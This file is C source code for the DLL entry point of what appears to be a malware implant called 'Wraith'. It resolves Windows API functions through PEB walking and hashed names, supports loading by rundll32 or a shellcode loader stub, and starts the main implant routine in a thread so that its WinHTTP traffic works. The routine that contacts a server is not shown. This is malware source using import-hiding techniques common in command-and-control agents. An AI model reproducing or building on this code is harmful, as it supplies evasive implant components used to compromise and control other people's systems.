#include <Wraith.h>

#ifndef SHELLCODE
/* Export this for rundll32 or any other program that requires and exported functions */
DLLEXPORT VOID Start( )
{
    /* prevent exiting if started using rundll32 or something */
    PVOID Kernel32  = LdrModulePeb( H_MODULE_KERNEL32 );
    VOID ( WINAPI *DoSleep ) (
        DWORD
    ) = LdrFunctionAddr( Kernel32, H_FUNC_SLEEP );

    // calling sleep lowers the CPU consumed in this loop
    while ( TRUE ) {
        DoSleep( 24 * 60 * 60 * 1000 );
    }
}
#endif

/* this is our entrypoint for the Dll (also for shellcode) */
DLLEXPORT BOOL WINAPI DllMain(
    IN     HINSTANCE hDllBase,
    IN     DWORD     Reason,
    _Inout_ LPVOID    Reserved
) {
    PVOID Kernel32 = NULL;
    HANDLE ( WINAPI *NewThread ) (
            LPSECURITY_ATTRIBUTES,
            SIZE_T,
            LPTHREAD_START_ROUTINE,
            LPVOID,
            DWORD,
            LPDWORD
    ) = NULL;

    if ( Reason == DLL_PROCESS_ATTACH )
    {
#ifdef SHELLCODE
        /* we dont need to make a new thread since we get loaded by our
         * shellcode loader stub. it calls the entry directly */
        WraithMain( hDllBase, Reserved );
#else
        /* winhttp does not like http requests from inside DllMain
         * (ERROR_INVALID_STATE) so start our own thread and return */
        Kernel32  = LdrModulePeb( H_MODULE_KERNEL32 );
        NewThread = LdrFunctionAddr( Kernel32, H_FUNC_CREATETHREAD );

        NewThread( NULL, 0, C_PTR( WraithMain ), hDllBase, 0, NULL );
#endif
        return TRUE;
    }

    return FALSE;
}
